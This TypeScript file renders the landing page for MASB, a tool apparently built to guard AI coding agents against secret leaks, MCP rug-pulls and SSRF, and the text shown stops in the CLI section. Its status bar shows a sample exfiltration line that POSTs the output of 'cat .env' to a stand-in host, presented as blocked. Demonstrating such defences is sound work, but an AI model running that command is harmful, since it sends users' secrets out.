export interface LandingHtmlOptions {
  rulepackVersion: string;
  cveCount: number;
  domainCount: number;
  packageCount: number;
  isSignedIn: boolean;
}

const esc = (s: string) => s.replace(/[&<>"']/g, (ch) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[ch] ?? ch));

const SHOT_BASE = 'https://raw.githubusercontent.com/agavish/MASB/main/brand/screenshots';

export function renderLandingHtml(opts: LandingHtmlOptions): string {
  const jsonLd = JSON.stringify({
    '@context': 'https://schema.org',
    '@type': 'SoftwareApplication',
    name: 'MASB (MCP Access Security Broker)',
    alternateName: 'masb-cli',
    applicationCategory: 'SecurityApplication',
    operatingSystem: 'Cloudflare Workers, Vercel Edge, Linux, macOS, Docker',
    description: 'Zero-config, sub-millisecond Edge and Local Airlock for AI Agents, MCP Servers, Google A2A Agents, and Bash/HTTP Egress. Stops 10/10 OWASP LLM Top 10 threats with NSA CNSA 2.0 post-quantum cryptography.',
    url: 'https://github.com/agavish/MASB',
    downloadUrl: 'https://www.npmjs.com/package/masb-cli',
    codeRepository: 'https://github.com/agavish/MASB',
    softwareVersion: '0.3.2',
    license: 'https://opensource.org/licenses/MIT',
    offers: { '@type': 'Offer', price: '0', priceCurrency: 'USD' },
  });

  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<title>MASB: MCP Access Security Broker | Trust No Tool</title>
<meta name="description" content="One sub-millisecond airlock for every MCP server, Google A2A agent, and local bash command. Stops secret leaks, rug-pulls, SQL mutations, SSRF, and TLS-SNI fronting." />
<meta property="og:type" content="website" />
<meta property="og:title" content="MASB: MCP Access Security Broker" />
<meta property="og:description" content="Trust no tool. Sub-millisecond Edge + Local Airlock for MCP, Google A2A, and Bash Egress." />
<meta property="og:image" content="https://raw.githubusercontent.com/agavish/MASB/main/brand/og-social-1280x640.png" />
<meta name="twitter:card" content="summary_large_image" />
<meta name="twitter:title" content="MASB: MCP Access Security Broker" />
<meta name="twitter:description" content="Trust no tool. Sub-millisecond Edge + Local Airlock for MCP, Google A2A, and Bash Egress." />
<meta name="twitter:image" content="https://raw.githubusercontent.com/agavish/MASB/main/brand/og-social-1280x640.png" />
<link rel="icon" type="image/svg+xml" href="/favicon.svg" />
<link rel="alternate" type="text/plain" href="/llms.txt" title="MASB Machine-Readable Specification for AI Agents" />
<link rel="alternate" type="application/json" href="/api/health" title="MASB Health and Threat-Intel Posture" />
<script type="application/ld+json">${jsonLd}</script>
<style>
:root {
  color-scheme: dark;
  --background: #09090b;
  --card: #111114;
  --content: #16161b;
  --border: #24242b;
  --border-hi: #34343f;
  --foreground: #f4f4f0;
  --muted-foreground: #8c8c98;
  --primary: #ff4d00;
  --primary-hover: #e04400;
  --success: #00e599;
  --error: #ef4444;
  --npm: #cb3837;
  --mono: ui-monospace, SFMono-Regular, "JetBrains Mono", Menlo, Consolas, monospace;
  --sans: -apple-system, BlinkMacSystemFont, "Inter", "Helvetica Neue", Arial, sans-serif;
}
* { box-sizing: border-box; }
html { scroll-behavior: smooth; }
html, body { margin: 0; padding: 0; background: var(--background); color: var(--foreground); font-family: var(--sans); -webkit-font-smoothing: antialiased; }
body {
  background-image: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='64' height='64' viewBox='0 0 64 64'%3E%3Cpath d='M64 0H0V64' fill='none' stroke='%23ffffff' stroke-opacity='0.025' stroke-width='1'/%3E%3C/svg%3E");
  background-size: 64px 64px;
}
a { color: inherit; text-decoration: none; }
code, pre { font-family: var(--mono); }

.wrap { max-width: 1120px; margin: 0 auto; padding: 0 24px; }

/* Header */
header { border-bottom: 1px solid var(--border); background: rgba(9, 9, 11, 0.94); position: sticky; top: 0; z-index: 20; backdrop-filter: blur(8px); }
.nav { height: 60px; display: flex; align-items: center; justify-content: space-between; gap: 12px; }
.brand-group { display: flex; align-items: center; gap: 10px; min-width: 0; }
.brand { display: flex; align-items: center; gap: 9px; font-weight: 700; letter-spacing: -0.02em; font-size: 18px; flex-shrink: 0; }
.brand-dot { color: var(--primary); }
.npm-badge { display: inline-flex; align-items: center; border: 1px solid var(--border-hi); border-radius: 4px; overflow: hidden; font-family: var(--mono); font-size: 11px; line-height: 1; transition: border-color 140ms ease; flex-shrink: 0; }
.npm-badge:hover { border-color: var(--foreground); }
.npm-badge .npm-lbl { background: var(--npm); color: #ffffff; font-weight: 700; padding: 4px 7px; letter-spacing: 0.02em; }
.npm-badge .npm-ver { background: var(--card); color: var(--foreground); padding: 4px 8px; }
.nav-links { display: flex; align-items: center; gap: 16px; font-size: 13px; color: var(--muted-foreground); }
.nav-links a:hover { color: var(--foreground); }
.btn { display: inline-flex; align-items: center; justify-content: center; gap: 8px; height: 34px; padding: 0 14px; border-radius: 4px; font-size: 13px; font-weight: 600; border: 1px solid var(--border-hi); background: var(--card); color: var(--foreground); cursor: pointer; white-space: nowrap; flex-shrink: 0; transition: border-color 140ms ease, background 140ms ease; }
.btn:hover { border-color: var(--foreground); background: var(--content); }
.btn.primary { background: var(--primary); border-color: var(--primary); color: #09090b; }
.btn.primary:hover { background: var(--primary-hover); border-color: var(--primary-hover); }

/* Hero */
.hero { padding: 44px 0 28px; display: grid; grid-template-columns: 1.2fr 0.8fr; gap: 32px; align-items: end; }
.eyebrow { font-family: var(--mono); font-size: 11px; letter-spacing: 0.1em; text-transform: uppercase; color: var(--primary); margin-bottom: 12px; display: flex; align-items: center; gap: 8px; }
.eyebrow-dot { width: 6px; height: 6px; border-radius: 50%; background: var(--success); display: inline-block; flex-shrink: 0; }
h1 { margin: 0 0 14px; font-size: clamp(30px, 4.1vw, 46px); font-weight: 700; letter-spacing: -0.03em; line-height: 1.08; }
.lead { margin: 0; color: var(--muted-foreground); font-size: 16px; line-height: 1.55; max-width: 580px; }
.hero-actions { display: flex; flex-direction: column; gap: 10px; align-items: flex-end; }
.cmd-bar { width: 100%; max-width: 420px; display: flex; align-items: center; justify-content: space-between; gap: 8px; background: var(--card); border: 1px solid var(--border-hi); border-radius: 4px; padding: 8px 10px 8px 12px; font-family: var(--mono); font-size: 12.5px; }
.cmd-bar code { color: var(--foreground); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
.copy-btn { background: transparent; border: 1px solid var(--border-hi); color: var(--muted-foreground); font-family: var(--mono); font-size: 11px; padding: 4px 9px; border-radius: 3px; cursor: pointer; flex-shrink: 0; }
.copy-btn:hover { color: var(--foreground); border-color: var(--foreground); }
.hero-meta { display: flex; gap: 14px; flex-wrap: wrap; font-family: var(--mono); font-size: 11.5px; color: var(--muted-foreground); }
.hero-meta a { color: var(--foreground); border-bottom: 1px solid var(--border-hi); padding-bottom: 1px; }
.hero-meta a:hover { border-color: var(--primary); color: var(--primary); }

/* Stage (Live Traffic Visualizer) */
.stage-card { background: var(--card); border: 1px solid var(--border); border-radius: 8px; overflow: hidden; margin-bottom: 36px; }
.stage-head { padding: 12px 16px; border-bottom: 1px solid var(--border); display: flex; align-items: center; justify-content: space-between; gap: 12px; flex-wrap: wrap; }
.stage-title { display: flex; align-items: center; gap: 10px; font-family: var(--mono); font-size: 11.5px; letter-spacing: 0.08em; text-transform: uppercase; color: var(--foreground); }
.seg { display: inline-flex; border: 1px solid var(--border-hi); border-radius: 4px; overflow: hidden; background: var(--background); }
.seg button { border: none; background: transparent; color: var(--muted-foreground); font-family: var(--mono); font-size: 11.5px; font-weight: 600; padding: 6px 12px; cursor: pointer; }
.seg button.active { background: var(--foreground); color: #09090b; }
.seg button.active.danger { background: var(--error); color: #ffffff; }

.scenario-bar { padding: 10px 16px; border-bottom: 1px solid var(--border); background: var(--background); display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }
.scenario-label { font-family: var(--mono); font-size: 10.5px; letter-spacing: 0.08em; text-transform: uppercase; color: var(--muted-foreground); margin-right: 4px; }
.chip { font-family: var(--mono); font-size: 11.5px; padding: 5px 10px; border-radius: 4px; border: 1px solid var(--border); background: var(--card); color: var(--muted-foreground); cursor: pointer; transition: border-color 120ms ease, color 120ms ease; }
.chip:hover { border-color: var(--border-hi); color: var(--foreground); }
.chip.active { border-color: var(--primary); color: var(--foreground); background: rgba(255, 77, 0, 0.08); }

.svg-wrap { padding: 12px 12px 4px; background: var(--background); overflow-x: auto; }
#traffic-svg { width: 100%; height: auto; display: block; min-width: 680px; }

.status-bar { padding: 11px 16px; border-top: 1px solid var(--border); background: var(--card); display: flex; align-items: center; justify-content: space-between; gap: 12px; flex-wrap: wrap; font-family: var(--mono); font-size: 12px; }
.status-left { display: flex; align-items: center; gap: 10px; min-width: 0; }
.verdict-pill { font-size: 10.5px; font-weight: 700; padding: 2px 7px; border-radius: 3px; letter-spacing: 0.06em; text-transform: uppercase; flex-shrink: 0; }
.verdict-pill.block { background: rgba(239, 68, 68, 0.14); color: var(--error); border: 1px solid rgba(239, 68, 68, 0.4); }
.verdict-pill.breach { background: var(--error); color: #ffffff; border: 1px solid var(--error); }
.status-msg { color: var(--foreground); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
.status-metrics { color: var(--muted-foreground); font-size: 11.5px; flex-shrink: 0; }

/* Sections */
section { padding: 34px 0; border-top: 1px solid var(--border); }
.sec-head { display: flex; justify-content: space-between; align-items: baseline; gap: 16px; flex-wrap: wrap; margin-bottom: 18px; }
.kicker { font-family: var(--mono); font-size: 10.5px; letter-spacing: 0.12em; text-transform: uppercase; color: var(--primary); margin-bottom: 6px; }
h2 { margin: 0; font-size: 22px; font-weight: 600; letter-spacing: -0.02em; }
.sec-sub { font-size: 14px; color: var(--muted-foreground); margin-top: 4px; }

/* Human Screenshot Showcase (Browser Frame) */
.showcase { background: var(--card); border: 1px solid var(--border); border-radius: 8px; overflow: hidden; }
.tab-strip { display: flex; gap: 8px; flex-wrap: wrap; padding: 12px 16px; border-bottom: 1px solid var(--border); background: var(--background); }
.cap-tab { font-family: var(--mono); font-size: 11.5px; padding: 6px 12px; border-radius: 4px; border: 1px solid var(--border); background: var(--card); color: var(--muted-foreground); cursor: pointer; transition: border-color 120ms ease, color 120ms ease; }
.cap-tab:hover { color: var(--foreground); border-color: var(--border-hi); }
.cap-tab.active { border-color: var(--primary); color: var(--foreground); background: rgba(255, 77, 0, 0.08); }

.browser-bar { display: flex; align-items: center; justify-content: space-between; gap: 12px; padding: 9px 14px; border-bottom: 1px solid var(--border); background: var(--content); font-family: var(--mono); font-size: 11px; color: var(--muted-foreground); }
.dots { display: flex; gap: 6px; }
.dots i { width: 8px; height: 8px; border-radius: 50%; background: var(--border-hi); display: inline-block; }
.url-pill { background: var(--background); border: 1px solid var(--border); border-radius: 3px; padding: 3px 10px; color: var(--foreground); font-size: 11px; }
.shot-frame { background: #09090b; position: relative; aspect-ratio: 16 / 9.5; overflow: hidden; }
.shot-frame img { width: 100%; height: 100%; object-fit: cover; object-position: top left; display: block; }
.showcase-foot { padding: 12px 16px; border-top: 1px solid var(--border); display: flex; align-items: center; justify-content: space-between; gap: 12px; flex-wrap: wrap; background: var(--card); }
.showcase-caption { font-size: 13.5px; color: var(--muted-foreground); }
.showcase-caption strong { color: var(--foreground); }

/* Agent CLI Showcase (Swiss Terminal Frame) */
.term-body { background: #09090b; padding: 18px 20px; font-family: var(--mono); font-size: 12.5px; line-height: 1.65; overflow-x: auto; min-height: 270px; margin: 0; color: var(--foreground); }
.t-dim { color: #52525e; }
.t-muted { color: #8c8c98; }
.t-orange { color: #ff4d00; font-weight: 700; }
.t-mint { color: #00e599; font-weight: 700; }
.t-red { color: #ef4444; font-weight: 700; }
.t-bone { color: #f4f4f0; font-weight: 600; }
.t-badge-ok { background: rgba(0, 229, 153, 0.14); color: #00e599; padding: 1px 6px; border-radius: 2px; font-weight: 700; }
.t-badge-blk { background: rgba(239, 68, 68, 0.16); color: #ef4444; padding: 1px 6px; border-radius: 2px; font-weight: 700; }
.t-badge-info { background: rgba(255, 77, 0, 0.14); color: #ff4d00; padding: 1px 6px; border-radius: 2px; font-weight: 700; }

/* Agent Prompt Box (disappear.gavish.ai pattern) */
.prompt-box { margin-top: 18px; background: var(--card); border: 1px solid var(--border-hi); border-radius: 6px; padding: 16px 18px; display: flex; justify-content: space-between; align-items: center; gap: 16px; flex-wrap: wrap; }
.prompt-text { font-family: var(--mono); font-size: 12.5px; color: var(--foreground); line-height: 1.5; max-width: 760px; }
.prompt-label { font-family: var(--mono); font-size: 10.5px; letter-spacing: 0.1em; text-transform: uppercase; color: var(--muted-foreground); margin-bottom: 4px; }

/* Attack Surface Table */
.table-wrap { border: 1px solid var(--border); border-radius: 6px; overflow-x: auto; background: var(--card); }
table { width: 100%; border-collapse: collapse; font-size: 13px; text-align: left; }
th { font-family: var(--mono); font-size: 10.5px; letter-spacing: 0.08em; text-transform: uppercase; color: var(--muted-foreground); padding: 11px 14px; border-bottom: 1px solid var(--border); background: var(--background); font-weight: 600; }
td { padding: 12px 14px; border-bottom: 1px solid var(--border); vertical-align: top; line-height: 1.45; }
tr:last-child td { border-bottom: none; }
.mono-tag { font-family: var(--mono); font-size: 11.5px; color: var(--foreground); }
.rule-tag { font-family: var(--mono); font-size: 11px; color: var(--primary); }
.muted { color: var(--muted-foreground); }

/* Footer */
footer { border-top: 1px solid var(--border); padding: 24px 0 40px; font-family: var(--mono); font-size: 11.5px; color: var(--muted-foreground); display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 12px; }
.foot-links { display: flex; gap: 16px; flex-wrap: wrap; }
.foot-links a:hover { color: var(--foreground); }

@media (max-width: 860px) {
  .hero { grid-template-columns: 1fr; padding: 30px 0 20px; }
  .hero-actions { align-items: stretch; }
  .cmd-bar { max-width: none; }
  .nav-links .hide-sm { display: none; }
  .nav-links { gap: 10px; }
  .btn { padding: 0 11px; font-size: 12px; }
  .npm-badge .npm-ver { display: none; }
}
</style>
</head>
<body>
<header>
  <div class="wrap nav">
    <div class="brand-group">
      <a class="brand" href="/">
        <svg width="24" height="24" viewBox="0 0 64 64" fill="none" aria-hidden="true">
          <rect width="64" height="64" rx="10" fill="#111114" stroke="#27272A" stroke-width="2"/>
          <polygon points="32,8 52,18 52,36 44,48 32,56 20,48 12,36 12,18" stroke="#F4F4F0" stroke-width="2.8" stroke-linejoin="miter"/>
          <line x1="12" y1="18" x2="32" y2="32" stroke="#F4F4F0" stroke-width="2.2"/>
          <line x1="52" y1="18" x2="32" y2="32" stroke="#F4F4F0" stroke-width="2.2"/>
          <line x1="12" y1="36" x2="32" y2="32" stroke="#F4F4F0" stroke-width="2.2"/>
          <line x1="52" y1="36" x2="32" y2="32" stroke="#F4F4F0" stroke-width="2.2"/>
          <circle cx="32" cy="32" r="5.5" fill="#FF4D00"/>
        </svg>
        <span>MASB<span class="brand-dot">.</span></span>
      </a>
      <a class="npm-badge" href="https://www.npmjs.com/package/masb-cli" target="_blank" rel="noopener noreferrer" aria-label="masb-cli on npm v0.3.2">
        <span class="npm-lbl">npm</span>
        <span class="npm-ver">masb-cli@0.3.2</span>
      </a>
    </div>
    <nav class="nav-links" aria-label="Primary">
      <a class="hide-sm" href="#humans">For Humans</a>
      <a class="hide-sm" href="#agents">For Agents</a>
      <a class="hide-sm" href="#attack-surface">Attack Surface</a>
      <a href="/llms.txt">llms.txt</a>
      <a class="hide-sm" href="https://github.com/agavish/MASB" target="_blank" rel="noopener noreferrer">GitHub</a>
      <a class="btn primary" href="/admin">${opts.isSignedIn ? 'Open Control Plane' : 'Control Plane'}</a>
    </nav>
  </div>
</header>

<main class="wrap">
  <section class="hero" style="border-top:none;">
    <div>
      <div class="eyebrow"><span class="eyebrow-dot"></span> Rulepack v${esc(opts.rulepackVersion)} · ${opts.cveCount} CVEs · ${opts.domainCount} Malicious Domains · CNSA 2.0</div>
      <h1>Trust no tool.<br/>One airlock for every AI agent.</h1>
      <p class="lead">MASB sits between your coding agents and the outside world. It stops secret leaks, MCP rug-pulls, destructive writes, A2A SSRF, and bash exfiltration in under 1 ms before a single byte leaves.</p>
    </div>
    <div class="hero-actions">
      <div class="cmd-bar">
        <code>npx masb-cli@latest deploy --cf</code>
        <button class="copy-btn" type="button" data-copy="npx masb-cli@latest deploy --cf">Copy</button>
      </div>
      <div class="hero-meta">
        <span>200/200 OWASP stopped</span>
        <span>0.0% FPR</span>
        <a href="https://www.npmjs.com/package/masb-cli" target="_blank" rel="noopener noreferrer">npm</a>
        <a href="/llms.txt">llms.txt</a>
        <a href="/api/health">health</a>
      </div>
    </div>
  </section>

  <!-- Live Traffic & Attack Surface Visualizer -->
  <div class="stage-card" aria-label="Interactive Live Traffic and Attack Surface Visualizer">
    <div class="stage-head">
      <div class="stage-title">
        <span>Live Traffic &amp; Attack Surface</span>
        <span style="color:var(--muted-foreground);">·</span>
        <span id="mode-indicator" style="color:var(--success);">AIRLOCK ENFORCING</span>
      </div>
      <div class="seg" role="group" aria-label="Protection Mode">
        <button id="btn-with" type="button" class="active">With MASB</button>
        <button id="btn-without" type="button">Without MASB</button>
      </div>
    </div>

    <div class="scenario-bar" role="group" aria-label="Attack Scenarios">
      <span class="scenario-label">Simulate Threat:</span>
      <button class="chip active" type="button" data-scenario="dlp">Bash .env Leak</button>
      <button class="chip" type="button" data-scenario="rugpull">MCP Rug-Pull</button>
      <button class="chip" type="button" data-scenario="readonly">SQL Write (--readonly)</button>
      <button class="chip" type="button" data-scenario="a2a">A2A IMDS SSRF</button>
      <button class="chip" type="button" data-scenario="sni">TLS-SNI Fronting</button>
    </div>

    <div class="svg-wrap">
      <svg id="traffic-svg" viewBox="0 0 960 396" role="img" aria-labelledby="svg-title svg-desc">
        <title id="svg-title">MASB Live Traffic and Attack Surface Architecture</title>
        <desc id="svg-desc">Spatial diagram showing AI agents and local bash traffic flowing through the MASB airlock to MCP servers, Google A2A agents, and external egress, blocking attacks in real time.</desc>
        <defs>
          <marker id="arrow-muted" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1.5 L 8 5 L 0 8.5 z" fill="#525260" />
          </marker>
        </defs>

        <text x="28" y="28" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10" letter-spacing="0.12em">UNTRUSTED ORIGIN</text>
        <text x="360" y="28" fill="#ff4d00" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10" letter-spacing="0.12em">DETERMINISTIC AIRLOCK</text>
        <text x="724" y="28" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10" letter-spacing="0.12em">PROTECTED TARGETS</text>

        <!-- Orthogonal Static Connectors -->
        <path d="M 236 112 L 356 112" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />
        <path d="M 236 284 L 356 284" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />
        <path d="M 600 88 L 720 88" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />
        <path d="M 600 200 L 720 200" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />
        <path d="M 600 312 L 720 312" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />

        <rect x="262" y="102" width="72" height="20" rx="2" fill="#09090b" />
        <text x="298" y="115" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">MCP / A2A</text>
        <rect x="256" y="274" width="84" height="20" rx="2" fill="#09090b" />
        <text x="298" y="287" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">HTTP / STDIO</text>
        <rect x="630" y="78" width="60" height="20" rx="2" fill="#09090b" />
        <text x="660" y="91" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">/MCP/*</text>
        <rect x="630" y="190" width="60" height="20" rx="2" fill="#09090b" />
        <text x="660" y="203" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">/A2A/*</text>
        <rect x="624" y="302" width="72" height="20" rx="2" fill="#09090b" />
        <text x="660" y="315" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">TLS-SNI</text>

        <!-- Invisible Full Packet Tracks -->
        <path id="track-mcp" d="M 236 112 L 296 112 Q 304 112 304 104 L 304 96 Q 304 88 312 88 L 720 88" fill="none" stroke="none" />
        <path id="track-a2a" d="M 236 112 L 296 112 Q 304 112 304 120 L 304 192 Q 304 200 312 200 L 720 200" fill="none" stroke="none" />
        <path id="track-egress" d="M 236 284 L 296 284 Q 304 284 304 292 L 304 304 Q 304 312 312 312 L 720 312" fill="none" stroke="none" />

        <!-- Node 1: AI Agents -->
        <g id="node-agents">
          <rect x="28" y="56" width="208" height="112" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="44" y="84" fill="#f4f4f0" font-size="14" font-weight="600">AI Coding Agents</text>
          <text x="44" y="106" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">Claude · Cursor · Codex</text>
          <text x="44" y="124" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">OpenClaw · Grok · VS Code</text>
          <rect x="44" y="138" width="96" height="18" rx="3" fill="#18181f" stroke="#2a2a34" stroke-width="1" />
          <text x="92" y="150" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5">PROMPT DRIVEN</text>
        </g>

        <!-- Node 2: Local Bash & Shell -->
        <g id="node-bash">
          <rect x="28" y="228" width="208" height="112" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="44" y="256" fill="#f4f4f0" font-size="14" font-weight="600">Local Bash &amp; Shell</text>
          <text x="44" y="278" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">curl · python · npm</text>
          <text x="44" y="296" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">local stdio MCP servers</text>
          <rect x="44" y="310" width="110" height="18" rx="3" fill="#18181f" stroke="#2a2a34" stroke-width="1" />
          <text x="99" y="322" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5">BYPASSES PROMPTS</text>
        </g>

        <!-- Node 3: Focal MASB Airlock -->
        <g id="node-masb">
          <rect id="masb-box" x="360" y="44" width="240" height="312" rx="8" fill="#111114" stroke="#ff4d00" stroke-width="1.5" />
          <line id="masb-wall" x1="360" y1="52" x2="360" y2="348" stroke="#ff4d00" stroke-width="3" />
          <text x="380" y="74" fill="#f4f4f0" font-size="16" font-weight="700">MASB Airlock</text>
          <text id="masb-sub" x="380" y="94" fill="#ff4d00" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10.5">&lt; 1ms · EDGE + LOCAL · PQC</text>

          <rect x="376" y="112" width="208" height="62" rx="4" fill="#16161b" stroke="#272732" stroke-width="1" />
          <text x="388" y="134" fill="#f4f4f0" font-size="12" font-weight="600">1. Integrity &amp; Read-Only</text>
          <text x="388" y="154" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">SHA-384 pins · --readonly lock</text>

          <rect x="376" y="186" width="208" height="62" rx="4" fill="#16161b" stroke="#272732" stroke-width="1" />
          <text x="388" y="208" fill="#f4f4f0" font-size="12" font-weight="600">2. Taint &amp; A2A SSRF</text>
          <text x="388" y="228" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">CaMeL taint · IMDS block</text>

          <rect x="376" y="260" width="208" height="62" rx="4" fill="#16161b" stroke="#272732" stroke-width="1" />
          <text x="388" y="282" fill="#f4f4f0" font-size="12" font-weight="600">3. DLP &amp; TLS-SNI</text>
          <text x="388" y="302" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">Key scrub · 0-MITM SNI check</text>

          <text id="masb-bypass-label" x="480" y="344" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">ACTIVE · FAIL-CLOSED</text>
        </g>

        <!-- Node 4: MCP Servers -->
        <g id="node-mcp">
          <rect id="box-mcp" x="724" y="44" width="208" height="88" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="740" y="72" fill="#f4f4f0" font-size="14" font-weight="600">MCP Servers</text>
          <text x="740" y="94" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">GitHub · Postgres · Stripe</text>
          <text id="state-mcp" x="740" y="116" fill="#00e599" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">PINNED · PROTECTED</text>
        </g>

        <!-- Node 5: Google A2A Agents -->
        <g id="node-a2a">
          <rect id="box-a2a" x="724" y="156" width="208" height="88" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="740" y="184" fill="#f4f4f0" font-size="14" font-weight="600">Google A2A Agents</text>
          <text x="740" y="206" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">/.well-known/agent.json</text>
          <text id="state-a2a" x="740" y="228" fill="#00e599" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">CARD PINNED · SAFE</text>
        </g>

        <!-- Node 6: External Egress -->
        <g id="node-egress">
          <rect id="box-egress" x="724" y="268" width="208" height="88" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="740" y="296" fill="#f4f4f0" font-size="14" font-weight="600">External Egress</text>
          <text x="740" y="318" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">Webhooks · APIs · TLS</text>
          <text id="state-egress" x="740" y="340" fill="#00e599" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">DLP + SNI VERIFIED</text>
        </g>

        <g id="packet-layer"></g>

        <g id="block-flash" opacity="0">
          <circle id="flash-ring" cx="360" cy="200" r="14" fill="none" stroke="#ef4444" stroke-width="2" />
          <rect id="flash-pill" x="304" y="172" width="112" height="22" rx="3" fill="#ef4444" />
          <text id="flash-text" x="360" y="186" text-anchor="middle" fill="#ffffff" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10" font-weight="700">403 BLOCKED</text>
        </g>
      </svg>
    </div>

    <div class="status-bar" aria-live="polite">
      <div class="status-left">
        <span id="status-pill" class="verdict-pill block">403 DLP-001</span>
        <span id="status-msg" class="status-msg">POST drop.tld/hook $(cat .env) stopped by DLP-001 before bytes left localhost.</span>
      </div>
      <span id="status-metrics" class="status-metrics">0.4ms · 0 B upstream</span>
    </div>
  </div>

  <!-- FOR HUMANS: Interactive Screenshots of Key Capabilities -->
  <section id="humans">
    <div class="sec-head">
      <div>
        <div class="kicker">For Humans // Visual Control Plane</div>
        <h2>See every MCP server, risk score, and blocked attack in one screen.</h2>
        <div class="sec-sub">No YAML walls. New servers start in safe Dry-Run mode and lock to Enforced or Read-Only in one click.</div>
      </div>
      <a class="btn primary" href="/admin">${opts.isSignedIn ? 'Open Control Plane' : 'Sign In to Control Plane'}</a>
    </div>

    <div class="showcase">
      <div class="tab-strip" role="tablist" aria-label="Control Plane Capabilities">
        <button class="cap-tab active" type="button" data-shot="overview">1. Live Protection Test</button>
        <button class="cap-tab" type="button" data-shot="mcps">2. MCP Servers &amp; Read-Only</button>
        <button class="cap-tab" type="button" data-shot="intel">3. Threat Intel (10 Feeds)</button>
        <button class="cap-tab" type="button" data-shot="audit">4. Audit Chain &amp; Compliance</button>
      </div>
      <div class="browser-bar">
        <span class="dots"><i></i><i></i><i></i></span>
        <span class="url-pill" id="shot-url">https://masb.yourdomain.ai/admin/overview</span>
        <span>HttpOnly · CNSA 2.0</span>
      </div>
      <div class="shot-frame">
        <img id="shot-img" src="${SHOT_BASE}/overview.png" alt="MASB Control Plane Overview and Live Protection Test" />
      </div>
      <div class="showcase-foot">
        <div class="showcase-caption" id="shot-caption"><strong>Live Protection Test:</strong> Add a simulated malicious MCP and watch MASB block 4/4 real attacks in under 3 ms.</div>
        <a class="btn" href="/admin">Open Live View</a>
      </div>
    </div>
  </section>

  <!-- FOR AI AGENTS: Interactive Swiss CLI Visuals -->
  <section id="agents">
    <div class="sec-head">
      <div>
        <div class="kicker">For AI Agents // Headless CLI &amp; Local Airlocks</div>
        <h2>Zero-ambiguity CLI commands with structured <code>--json</code> output.</h2>
        <div class="sec-sub">Works out of the box with Claude Code, Cursor, Codex CLI, OpenClaw, Grok Build, Windsurf, and VS Code.</div>
      </div>
      <a class="btn" href="/llms.txt">Read /llms.txt</a>
    </div>

    <div class="showcase">
      <div class="tab-strip" role="tablist" aria-label="CLI Capabilities">
        <button class="cap-tab active" type="button" data-cli="scan">masb scan</button>
        <button class="cap-tab" type="button" data-cli="stdio">masb stdio --readonly</button>
        <button class="cap-tab" type="button" data-cli="proxy">masb proxy</button>
        <button class="cap-tab" type="button" data-cli="redteam">masb redteam</button>
        <button class="cap-tab" type="button" data-cli="secrsi">masb secrsi</button>
        <button class="cap-tab" type="button" data-cli="lock">masb lock --check</button>
      </div>
      <div class="browser-bar">
        <span class="dots"><i></i><i></i><i></i></span>
        <span class="url-pill" id="cli-cmd-title">$ npx masb-cli scan</span>
        <button class="copy-btn" type="button" id="cli-copy-btn" data-copy="npx masb-cli scan">Copy Command</button>
      </div>
